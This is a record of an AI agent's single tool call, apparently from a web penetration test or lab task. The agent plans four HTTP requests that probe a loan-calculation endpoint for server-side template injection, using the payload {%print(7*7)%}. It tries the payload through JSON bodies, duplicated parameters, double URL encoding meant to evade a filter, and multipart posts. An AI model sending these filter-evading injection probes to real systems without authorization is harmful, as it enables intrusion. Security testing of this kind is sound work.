# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"post_json_cpp_encoding_batch","next_movements":[{"content":"测试POST JSON Body、HPP、双重编码、multipart等变体通道","id":"test_post_json_cpp","op":"add"},{"id":"test_post_json_cpp","op":"doing"}],"server_name":"","tool_compose_payload":"[{\"call_id\":\"n1_post_json\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /total_loan_payments Content-Type:application/json body principal={%print(7*7)%} - 预期405因OPTIONS确认不接受POST\",\"depends_on\":[]},{\"call_id\":\"n2_hpp_test\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET principal={%print(7*7)%}\u0026principal=10000 HPP测试重复参数取第几个\",\"depends_on\":[]},{\"call_id\":\"n3_double_encode\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET principal=%257b%2525print(7*7)%257d%2525 双重URL编码是否绕过过滤\",\"depends_on\":[]},{\"call_id\":\"n4_multipart_post\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /total_loan_payments multipart/form-data principal含% - 确认是否也是405\",\"depends_on\":[]}]"}
```

